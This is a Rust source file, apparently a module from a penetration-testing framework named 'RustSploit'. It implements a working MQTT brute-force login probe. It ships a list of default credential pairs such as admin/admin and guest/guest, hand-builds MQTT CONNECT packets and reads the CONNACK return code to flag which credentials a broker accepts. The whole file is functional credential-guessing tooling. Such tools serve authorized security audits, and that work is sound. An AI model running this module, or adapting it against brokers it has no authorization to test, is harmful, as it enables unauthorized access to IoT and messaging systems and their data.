//! MQTT v3.1.1 CONNECT credential probe.

use crate::module::{ModuleCtx, ModuleOutcome};
use anyhow::Result;
use std::time::Duration;

use crate::module_info::{ModuleInfo, ModuleRank};
use crate::utils::LoginResult;
use crate::utils::creds_helper::{self, CredsRun};

const DEFAULT_PORT: u16 = 1883;

const DEFAULTS: &[(&str, &str)] = &[
    ("admin", "admin"),
    ("admin", "password"),
    ("admin", "public"),
    ("mqtt", "mqtt"),
    ("guest", "guest"),
    ("user", "user"),
];

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "MQTT Bruteforce".to_string(),
        description:
            "Tests MQTT v3.1.1 CONNECT authentication. Reads CONNACK return code to classify \
             accepted / bad-credentials / not-authorized. Single-target — scheduler does fan-out."
                .to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![
            "https://docs.oasis-open.org/mqtt/mqtt/v3.1.1/os/mqtt-v3.1.1-os.html".to_string(),
        ],
        disclosure_date: None,
        rank: ModuleRank::Normal,
        default_port: Some(1883),
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    creds_helper::run(
        ctx,
        CredsRun {
            service_name: "mqtt",
            default_port: DEFAULT_PORT,
            source_module: "creds/generic/mqtt_bruteforce",
            defaults: DEFAULTS,
            password_only: false,
            skip_precheck: false,
        },
        |host, port, user, pass, timeout| async move { probe(&host, port, &user, &pass, timeout).await },
    )
    .await
}

async fn probe(host: &str, port: u16, user: &str, pass: &str, timeout: Duration) -> LoginResult {
    use tokio::io::AsyncWriteExt;

    let addr = crate::utils::network::format_host_port(host, port);
    let mut stream = match crate::utils::creds_helper::connect_with_timeout(&addr, timeout).await {
        Ok(s) => s,
        Err(e) => {
            return LoginResult::Error {
                message: format!("connect: {e}"),
                retryable: true,
            };
        }
    };

    // CONNECT — variable header + payload.
    // Variable header: protocol name "MQTT" (2-byte len + bytes), level=4,
    // flags(0xc2 = username+password, clean session), keep-alive=60.
    let client_id = format!("rs-{}", rand::random::<u32>());
    // MQTT length-prefixed strings cap at 65535 bytes. An oversized
    // credential must be skipped outright: clamping the length field while
    // appending all bytes desyncs the CONNECT packet and misreads CONNACK.
    if user.len() > usize::from(u16::MAX)
        || pass.len() > usize::from(u16::MAX)
        || client_id.len() > usize::from(u16::MAX)
    {
        return LoginResult::Error {
            message: "credential exceeds MQTT 65535-byte string limit — skipped".to_string(),
            retryable: false,
        };
    }
    let mut payload = Vec::new();
    push_str(&mut payload, &client_id);
    push_str(&mut payload, user);
    push_str(&mut payload, pass);

    let mut variable = Vec::new();
    push_str(&mut variable, "MQTT");
    variable.push(4); // protocol level
    variable.push(0xc2); // username + password + clean session
    variable.extend_from_slice(&60u16.to_be_bytes()); // keep alive

    let mut packet = Vec::new();
    packet.push(0x10); // CONNECT
    let remaining_len = variable.len() + payload.len();
    encode_remaining_length(&mut packet, remaining_len);
    packet.extend_from_slice(&variable);
    packet.extend_from_slice(&payload);

    if let Err(e) = stream.write_all(&packet).await {
        return LoginResult::Error {
            message: format!("write CONNECT: {e}"),
            retryable: true,
        };
    }

    // Read CONNACK fixed header (1 byte) + remaining length (1 byte) +
    // session-present (1) + return code (1).
    let mut buf = [0u8; 4];
    if let Err(e) =
        crate::utils::creds_helper::read_exact_with_timeout(&mut stream, &mut buf, timeout).await
    {
        return LoginResult::Error {
            message: format!("read CONNACK: {e}"),
            retryable: true,
        };
    }
    let [packet_type, _remaining_len, _session_present, return_code] = buf;
    if packet_type != 0x20 {
        return LoginResult::Error {
            message: format!("not a CONNACK (type 0x{packet_type:02x})"),
            retryable: false,
        };
    }
    match return_code {
        0 => LoginResult::Success,
        4 | 5 => LoginResult::AuthFailed, // bad credentials / not authorized
        other => LoginResult::Error {
            message: format!("CONNACK return code {other}"),
            retryable: false,
        },
    }
}

fn push_str(buf: &mut Vec<u8>, s: &str) {
    let bytes = s.as_bytes();
    // Truncate defensively to the u16 length-field limit so the length and
    // the bytes appended can never disagree. (`get(..65535)` yields the
    // fitting prefix for over-long input and None for shorter input, whose
    // full body then fits by construction.)
    let body: &[u8] = match bytes.get(..usize::from(u16::MAX)) {
        Some(fitting) => fitting,
        None => bytes,
    };
    let len = u16::try_from(body.len()).unwrap_or(u16::MAX);
    buf.extend_from_slice(&len.to_be_bytes());
    buf.extend_from_slice(body);
}

fn encode_remaining_length(buf: &mut Vec<u8>, mut value: usize) {
    loop {
        let mut byte = u8::try_from(value & 0x7f).unwrap_or(0);
        value >>= 7;
        if value > 0 {
            byte |= 0x80;
        }
        buf.push(byte);
        if value == 0 {
            break;
        }
    }
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/mqtt_bruteforce",
    native
);
